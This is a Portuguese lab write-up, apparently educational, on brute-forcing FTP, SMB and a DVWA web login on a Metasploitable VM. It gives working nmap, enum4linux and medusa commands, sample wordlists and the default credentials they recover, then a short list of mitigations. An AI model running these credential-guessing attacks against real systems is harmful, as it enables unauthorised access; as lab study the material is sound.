# Simulando um Ataque de Brute Force em serviços FTP, SMB e Formulário Web


Todos os testes foram feitos em um ambiente isolado com maquinas virtuais sem acesso a internet, apenas com o intuito para fins educacionais.

## Objetivo :
O objetivo foi realizar um mapeamento de portas em um servidor desprotegido, usando nmap para realizar o mapeamento das portas abertas, foi feito um ataque na porta FTP e SMB, com uma wordlist simples. Foi utilizado o medusa para realizar um password spraying em um servidor web mal configurado.

## Ambiente e Ferramentas :
- VM's : Kali Linux e Metasploitable.
- Programas : nmap, medusa e navegador Firefox.
- enum4linux e smbclient
- O Kali Linux e Metasploitable foram configurados em uma rede sem acesso a internet, apenas para comunicação entre si.

## Etapas Executadas
### 1. Enumeração
Para realizar a enumeração usamos o NMAP, com o ip do alvo em mãos rodamos o seguinte comando nmap ```-sV -p 21,22,80,445,139 192.168.56.102```  
Foi usado apenas nessas portas pois elas são as mais comuns para serem usadas em certos serviços.
- Flags : O comando -p foi usado para especificar quais portas serão escaneadas (ftp,smb,ssh, etc..), se ela está aberta e o -sV mostra qual a versão do serviço que esta sendo executado nela.

## 2. Ataque de brute force FTP, SMB e Formulário Web
### 2.1 - FTP : 
Criado uma wordlist simples de usuários e senhas através dos comandos seguintes comandos,
```echo -e "user\nmsfadmin\nadmin\nroot" > users.txt``` - para criar uma lista de usuários.
```echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt``` - para criar uma lista de senhas.

Após criar a wordlist a ser usada no ataque, podemos rodar o medusa com o seguinte comando :
```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
```
 Login : msfadmin e senha : msfadmin. Podemos rodar o comando ```ftp 192.168.56.102``` e inserir as credenciais obtidas, pronto conseguimos acesso ao serviço ftp do servidor desprotegido.
 
- Flags : -h especifica o ip do alvo, -U para informar a a lista de usuários, -P para informar a lista de senhas, -M para indicar o serviço a ser atacado, -t 6 para rodar 6 threads simultaneamente. 

### 2.2 Formulário web
Formulário a ser atacado : ```https://192.168.56.102/dvwa/login.php```  
Analise do formulário : campo de login, senha e botão de login. Usando o inspecionar do navegador Firefox, na aba network, percebemos que ao inserir um usuário e senha aleatório, o nevegador retorna usuário, password e login failed.
Usando a mesmo wordlist do ataque FTP, rodamos o seguinte comando :
```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \ 
-m 'FAIL=Login failed' -t 6
```
Após rodar o comando ele retorna o usuário : admin e senha : password, com isso conseguimos acessar o formulário web.

- Flags : -h especifica o ip do alvo, -U para informar a a lista de usuários, -P para informar a lista de senhas, -M para indicar o serviço a ser atacado, -t 6 para rodar 6 threads simultaneamente, -m especifica parâmetros especificos do modulo.


### 2.3 SMB
Iniciando o ataque, vamos rodar o seguinte comando 
```enum4linux -a 192.168.56.102 | tee enum4l_output.txt```
No resultado do comando conseguimos identificar usuários do sistema, após isso conseguimos criar uma wordlist
```echo -e "user\nmsfadmin\nservice" > smb_users.txt``` : Lista de usuários
```echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt``` : Lista de senhas
Podemos rodar o seguinte comando : 
```bash
medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```
Para validar podemos rodar o seguinte comando : 
```bash
smbclient -L //192.168.56.102 -U msfadmin
```
Podemos confirmar com a senha msfadmin e realizar o login. Pronto conseguimos acessar o servidor comprometido.

- Flags : -a ativa as técnicas de enumeração em seguida do ip, tee enum4l_output.txt grava o resultado do comando em um arquivo .txt, -h especifica o ip alvo, -U informa a lista de usuários, -P informa a lista de senhas, -M modulo especifico para ataques SMB, -t threads simultâneas, -T hosts em paralelo. Após executar ele retorna o usuário : msfadmin e a senha : msfadmin.


## Como se Proteger (Mitigação)
- 1° - Fechar portas de serviços que não estão sendo usados.
- 2° - Politicas de acesso minimo.
- 3° - Uma politica forte para a criação de senhas.
- 4° - Limites de login por IP
- 5° - Autenticação Multifator
- 6° - Monitoramento inteligente
